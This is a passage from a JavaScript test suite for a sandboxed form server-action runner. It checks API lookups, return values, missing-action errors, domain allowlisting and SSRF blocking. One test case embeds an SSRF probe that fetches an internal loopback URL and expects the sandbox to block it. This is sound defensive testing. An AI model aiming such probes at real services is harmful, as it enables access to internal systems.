      url: 'https://api.zippopotam.us/us/90210',
      status: 200,
      ok: true,
    });
    expect(lookupRes.logs[0]).toMatchObject({
      level: 'log',
      hook: 'action:lookupPostalCode',
    });

    // 2. Array and primitive return values preserved cleanly as `data`
    const arrRes = await runServerActionAsync(script, {
      action: 'listItems',
      formMeta: SHOWCASE_META,
    });
    expect(arrRes.ok).toBe(true);
    expect(arrRes.data).toEqual(['alpha', 'beta']);

    const fallbackRes = await runServerActionAsync(script, {
      action: 'ping',
      params: { msg: 'hi' },
      formMeta: SHOWCASE_META,
    });
    expect(fallbackRes.ok).toBe(true);
    expect(fallbackRes.data).toBe('pong:hi');

    // 3. Missing action returns clear error
    const missingRes = await runServerActionAsync(script, {
      action: 'doesNotExist',
      formMeta: SHOWCASE_META,
    });
    expect(missingRes.ok).toBe(false);
    expect(missingRes.data).toBeNull();
    expect(missingRes.error).toBe(
      'Server action "doesNotExist" is not defined in onSubmit.js'
    );

    // 4. Blocked domain enforcement
    const blockedDomain = await runServerActionAsync(
      script,
      {
        action: 'lookupPostalCode',
        params: { postalCode: '90210', country: 'us' },
        formMeta: SHOWCASE_META,
        scriptConfig: { allowedDomains: ['other.example.com'], secrets: {} },
      },
      { fetchImpl: mockFetch }
    );
    expect(blockedDomain.ok).toBe(false);
    expect(blockedDomain.error).toMatch(/not in allowedDomains/i);
    expect(blockedDomain.outboundRequests).toHaveLength(1);
    expect(blockedDomain.outboundRequests[0]?.ok).toBe(false);

    // 5. Private/loopback IP SSRF block
    const blockedIp = await runServerActionAsync(
      `const actions = { async probe(_p, ctx) { return await ctx.fetch('http://127.0.0.1:8080/internal'); } };`,
      {
        action: 'probe',
        formMeta: SHOWCASE_META,
        scriptConfig: { allowedDomains: ['api.zippopotam.us'], secrets: {} },
      },
      { fetchImpl: mockFetch }
    );
    expect(blockedIp.ok).toBe(false);
    expect(blockedIp.error).toMatch(/private or loopback/i);
  });
});
